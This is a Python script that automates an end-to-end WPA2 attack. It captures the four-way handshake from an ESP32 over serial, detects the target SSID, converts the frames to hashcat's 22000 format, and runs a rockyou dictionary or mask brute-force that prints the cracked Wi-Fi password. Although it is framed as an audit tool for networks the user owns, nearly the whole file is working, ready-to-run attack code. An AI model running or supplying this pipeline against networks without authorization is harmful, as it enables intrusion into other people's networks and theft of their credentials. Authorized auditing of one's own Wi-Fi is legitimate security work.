#!/usr/bin/env python3
"""
auto_audit.py - one-command, end-to-end WPA2 audit orchestrator.

This ties the whole pipeline together so you never copy frames by hand:

    ESP32 serial  ->  capture FRAME:<hex> lines
                  ->  save handshake.hex
                  ->  run wpa_to_hc22000.py   (build the .hc22000)
                  ->  run hashcat -m 22000     (dictionary attack)
                  ->  print the VERDICT

Use ONLY on a network you own or are explicitly authorized to test.

-----------------------------------------------------------------------------
Examples
-----------------------------------------------------------------------------
Live, fully automatic (read the handshake straight off the ESP32 on COM3):

    python auto_audit.py --port COM3 --wordlist rockyou.txt

Re-run the attack on frames you already captured (skip the serial step):

    python auto_audit.py --frames captures/handshake.hex --ssid MyWifi \
                         --wordlist rockyou.txt

Brute-force a known pattern with a mask instead of a wordlist (e.g. 8 digits):

    python auto_audit.py --frames captures/handshake.hex --ssid MyWifi \
                         --mask "?d?d?d?d?d?d?d?d"

-----------------------------------------------------------------------------
Notes
-----------------------------------------------------------------------------
* Live capture needs `pyserial`  ->  pip install -r tools/requirements.txt
  (only imported when --port is used; the --frames path is pure stdlib).
* When capturing live, the SSID is read automatically from the ESP32's scan
  output; pass --ssid to override, or when using --frames.
* Flash firmware/WPA2_Capture first, set TARGET_SSID, and have an authorized
  client (re)connect so the four-way handshake is produced.
"""
import argparse
import os
import subprocess
import sys
import time

# Reuse the converter's 802.11 / EAPOL parsing so we can tell, live, when a
# usable handshake (M1 + M2) has arrived and to read the SSID from a beacon.
_HERE = os.path.dirname(os.path.abspath(__file__))
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)
import wpa_to_hc22000 as conv  # noqa: E402


# --------------------------------------------------------------------------- #
# Handshake inspection                                                         #
# --------------------------------------------------------------------------- #
def classify(frames):
    """Return (has_m1, has_m2) for a list of raw 802.11 frames."""
    has_m1 = has_m2 = False
    for fr in frames:
        got = conv.get_eapol(fr)
        if not got:
            continue
        k = conv.parse_key(got[3])
        if not k:
            continue
        if k['ack'] and not k['mic_set']:
            has_m1 = True
        elif k['mic_set'] and not k['ack']:
            has_m2 = True
    return has_m1, has_m2


def have_pair(frames):
    """True once the frames contain a matched M1->M2 from one handshake
    (see wpa_to_hc22000.ordered_pair). A bare M1 + M2 from different connect
    attempts is NOT enough - that pair never cracks."""
    m1, m2 = conv.ordered_pair(conv.parsed_messages(frames))
    return m1 is not None and m2 is not None


def extract_ssid(frames):
    """Pull the SSID out of a captured beacon/probe-response, or None."""
    for fr in frames:
        if len(fr) < 38:
            continue
        ftype = (fr[0] >> 2) & 0x3
        fsub = (fr[0] >> 4) & 0xF
        # management (0) beacon (8) or probe response (5)
        if ftype != 0 or fsub not in (8, 5):
            continue
        pos = 24 + 12                       # mgmt header + fixed params
        if pos + 2 > len(fr) or fr[pos] != 0x00:   # tag 0 == SSID
            continue
        ln = fr[pos + 1]
        ssid = fr[pos + 2:pos + 2 + ln]
        if ssid and all(32 <= b < 127 for b in ssid):
            return ssid.decode()
    return None


# --------------------------------------------------------------------------- #
# Stage 1 - capture from serial                                               #
# --------------------------------------------------------------------------- #
def capture_serial(port, baud, timeout):
    try:
        import serial  # pyserial, imported lazily
    except ImportError:
        sys.exit("ERROR: pyserial is required for live capture.\n"
                 "       pip install -r tools/requirements.txt")

    print(f"[capture] opening {port} @ {baud} baud ...")
    try:
        ser = serial.Serial(port, baud, timeout=1)
    except Exception as exc:                 # noqa: BLE001
        sys.exit(f"ERROR: cannot open {port}: {exc}")

    # Pulse DTR/RTS to reset the board so it restarts and re-scans cleanly.
    try:
        ser.dtr = False
        ser.rts = True
        time.sleep(0.1)
        ser.rts = False
        time.sleep(0.2)
    except Exception:                        # noqa: BLE001
        pass

    print(f"[capture] listening up to {timeout}s for the handshake "
          f"(have an authorized client reconnect) ...")
    frames, raw_lines = [], []
    detected_ssid = None         # read from the firmware's "Target '...'" line
    deadline = time.time() + timeout
    last_status = None           # collapse repeated firmware status lines
    reboot_hits = 0              # detect a bootloader reset loop
    reboot_warned = False
    with ser:
        while time.time() < deadline:
            line = ser.readline().decode('ascii', 'ignore').strip()
            if not line:
                continue
            if line.startswith("FRAME:"):
                hexs = line[6:].strip()
                if len(hexs) % 2:
                    hexs = hexs[:-1]
                try:
                    frames.append(bytes.fromhex(hexs))
                    raw_lines.append(hexs)
                except ValueError:
                    continue
                m1, m2 = classify(frames)
                tags = ("M1 " if m1 else "") + ("M2 " if m2 else "")
                print(f"[capture] frames={len(frames)} {tags}".ljust(50))
                if have_pair(frames):          # a matched M1->M2, not just any
                    print("[capture] got a complete, matched handshake.")
                    break
                continue

            # Non-FRAME serial text. Grab the SSID the firmware prints so we
            # don't need --ssid, detect a reset loop, and otherwise keep the
            # console readable by not echoing identical status lines.
            if "Target '" in line and "' on channel" in line:
                try:
                    detected_ssid = line.split("Target '", 1)[1] \
                                        .split("' on channel", 1)[0]
                except IndexError:
                    pass
            if any(t in line for t in ("0x400805b4", "boot:0x", "rst:0x",
                                       "ets ", "load:0x")):
                reboot_hits += 1
                if reboot_hits > 20 and not reboot_warned:
                    print("\n[warn] the board is resetting repeatedly "
                          "(brown-out / loose USB?). Press EN or replug it.")
                    reboot_warned = True
                continue
            if line != last_status:         # a genuinely new status line
                print(f"[esp32] {line}")
                last_status = line
    return frames, raw_lines, detected_ssid


# --------------------------------------------------------------------------- #
# Helpers                                                                      #
# --------------------------------------------------------------------------- #
def load_frames_file(path):
    frames, raw_lines = [], []
    for fr in conv.read_frames(path):
        frames.append(fr)
        raw_lines.append(fr.hex())
    return frames, raw_lines


def save_hex(path, raw_lines):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    with open(path, "w") as f:
        f.write("# captured by auto_audit.py - raw 802.11 frames, one per line\n")
        for h in raw_lines:
            f.write(h + "\n")
    print(f"[save]   {len(raw_lines)} frames -> {path}")


def run_converter(hexfile, ssid, outfile):
    print(f"[convert] wpa_to_hc22000.py  ssid={ssid!r}")
    r = subprocess.run(
        [sys.executable, os.path.join(_HERE, "wpa_to_hc22000.py"),
         hexfile, ssid, outfile])
    if r.returncode != 0 or not os.path.exists(outfile):
        sys.exit("ERROR: conversion failed - no usable M1/M2 handshake. "
                 "Re-capture while a client reconnects.")
    return outfile


def run_hashcat(hc_bin, hcfile, cracked_out, wordlist=None, mask=None):
    # Use absolute paths and launch hashcat from its own folder, otherwise it
    # looks for ./OpenCL/ (its kernels) in the wrong directory and exits -1.
    hcfile = os.path.abspath(hcfile)
    cracked_out = os.path.abspath(cracked_out)
    hc_abs = os.path.abspath(hc_bin)
    hc_cwd = os.path.dirname(hc_abs) if os.path.dirname(hc_bin) else None
    if os.path.exists(cracked_out):
        os.remove(cracked_out)

    base = [hc_abs, "-m", "22000", "-w", "3", "--potfile-disable",
            "-o", cracked_out]
    if mask:                                  # brute-force / mask attack
        cmd = base + ["-a", "3", hcfile, mask]
    else:                                     # dictionary attack (default)
        if not wordlist or not os.path.exists(wordlist):
            sys.exit(f"ERROR: wordlist not found: {wordlist}")
        cmd = base + ["-a", "0", hcfile, os.path.abspath(wordlist)]
    print("[crack]  " + " ".join(cmd))
    t0 = time.time()
    r = subprocess.run(cmd, cwd=hc_cwd)
    elapsed = time.time() - t0

    password = None
    if os.path.exists(cracked_out):
        with open(cracked_out, encoding="utf-8", errors="replace") as f:
            first = f.readline().rstrip("\r\n")
        # hashcat -m 22000 writes "ap_mac:sta_mac:essid:password"; the
        # plaintext is the last field.
        if ":" in first:
            password = first.rsplit(":", 1)[-1]
    return r.returncode, password, elapsed


# --------------------------------------------------------------------------- #
# Main                                                                         #
# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(
        description="End-to-end WPA2 handshake capture + offline crack.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__)
    src = ap.add_mutually_exclusive_group(required=True)
    src.add_argument("--port", help="ESP32 serial port, e.g. COM3 or /dev/ttyUSB0")
    src.add_argument("--frames", help="use an existing frames.hex (skip capture)")
    ap.add_argument("--ssid", help="network name (auto-detected from the ESP32's "
                                   "scan output when capturing live; required with "
                                   "--frames unless a beacon was saved)")
    ap.add_argument("--baud", type=int, default=115200)
    ap.add_argument("--capture-timeout", type=int, default=120,
                    help="seconds to wait for the handshake (default 120)")
    ap.add_argument("--wordlist", default="rockyou.txt",
                    help="dictionary attack wordlist (default rockyou.txt)")
    ap.add_argument("--mask",
                    help="brute-force MASK instead of a wordlist, e.g. "
                         "\"?d?d?d?d?d?d?d?d\" for 8 digits "
                         "(hashcat -a 3). Charsets: ?d ?l ?u ?s ?a")
    ap.add_argument("--hashcat", default="hashcat", help="hashcat binary/path")
    ap.add_argument("--out-dir", default="captures",
                    help="where handshake.hex / .hc22000 / cracked.txt go")
    args = ap.parse_args()

    hexfile = os.path.join(args.out_dir, "handshake.hex")
    hcfile = os.path.join(args.out_dir, "out.hc22000")
    cracked = os.path.join(args.out_dir, "cracked.txt")

    # --- Stage 1: get the frames ------------------------------------------- #
    detected_ssid = None
    if args.port:
        frames, raw, detected_ssid = capture_serial(args.port, args.baud,
                                                    args.capture_timeout)
        if not frames:
            sys.exit("ERROR: no frames captured. Is the board flashed with "
                     "WPA2_Capture and TARGET_SSID set?")
        save_hex(hexfile, raw)
    else:
        hexfile = args.frames
        frames, _ = load_frames_file(hexfile)

    if not have_pair(frames):
        m1, m2 = classify(frames)
        sys.exit(f"ERROR: no matched M1->M2 from a single handshake "
                 f"(M1 seen={m1}, M2 seen={m2}). This happens when a client "
                 "retries connecting. Capture again during ONE clean reconnect.")

    # --- SSID: prefer --ssid, else the name the firmware reported, else a
    #     beacon if one was captured. ---------------------------------------- #
    ssid = args.ssid or detected_ssid or extract_ssid(frames)
    if not ssid:
        sys.exit("ERROR: could not determine SSID. Re-run with --ssid \"Name\".")
    print(f"[ssid]   using '{ssid}'")

    # --- Stage 2: convert -------------------------------------------------- #
    run_converter(hexfile, ssid, hcfile)

    # --- Stage 3: crack ---------------------------------------------------- #
    code, password, elapsed = run_hashcat(
        args.hashcat, hcfile, cracked,
        wordlist=None if args.mask else args.wordlist,
        mask=args.mask)

    # --- Verdict ----------------------------------------------------------- #
    bar = "=" * 56
    print("\n" + bar)
    print("  VERDICT")
    print(bar)
    print(f"  Network     : {ssid}")
    print(f"  Crack time  : {elapsed:.1f} s")
    if password is not None:
        print(f"  Result      : CRACKED")
        print(f"  Password    : {password}")
        print(bar)
        print("  Takeaway: this password is weak - it was in the wordlist.")
        print(bar)
        return 0
    if code == 1:
        space = "mask keyspace" if args.mask else "wordlist"
        print(f"  Result      : NOT CRACKED ({space} exhausted)")
        print(bar)
        if args.mask:
            print("  Takeaway: not in this mask - widen it or try a wordlist.")
        else:
            print("  Takeaway: the password is not in this wordlist - good sign.")
            print("  Try a bigger list or --mask, or the passphrase is strong.")
        print(bar)
        return 1
    print(f"  Result      : hashcat error (exit {code})")
    print(bar)
    return code


if __name__ == "__main__":
    sys.exit(main())
